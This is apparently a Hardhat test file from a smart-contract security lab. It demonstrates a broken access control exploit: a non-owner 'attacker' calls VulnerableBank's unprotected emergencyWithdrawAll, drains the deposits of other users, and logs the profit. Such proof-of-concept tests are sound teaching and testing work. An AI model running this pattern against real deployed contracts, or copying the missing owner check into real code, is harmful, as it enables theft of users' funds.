const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Access control attack on VulnerableBank", function () {
  it("lets anyone drain the bank via emergencyWithdrawAll", async function () {
    const [owner, alice, bob, attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();

    await bank.connect(alice).deposit({ value: ethers.parseEther("5") });
    await bank.connect(bob).deposit({ value: ethers.parseEther("5") });

    console.log("Bank balance before attack:", ethers.formatEther(await bank.getBalance()), "ETH");

    const attackerBalanceBefore = await ethers.provider.getBalance(attacker.address);

    // The attacker is not the owner, yet calls the privileged function directly
    const tx = await bank.connect(attacker).emergencyWithdrawAll();
    const receipt = await tx.wait();
    const gasCost = receipt.gasUsed * receipt.gasPrice;

    const attackerBalanceAfter = await ethers.provider.getBalance(attacker.address);
    const bankBalanceAfter = await bank.getBalance();

    console.log("Bank balance after attack: ", ethers.formatEther(bankBalanceAfter), "ETH");
    console.log("Attacker profit (net of gas):", ethers.formatEther(attackerBalanceAfter - attackerBalanceBefore + gasCost), "ETH");

    expect(bankBalanceAfter).to.equal(0n);
  });
});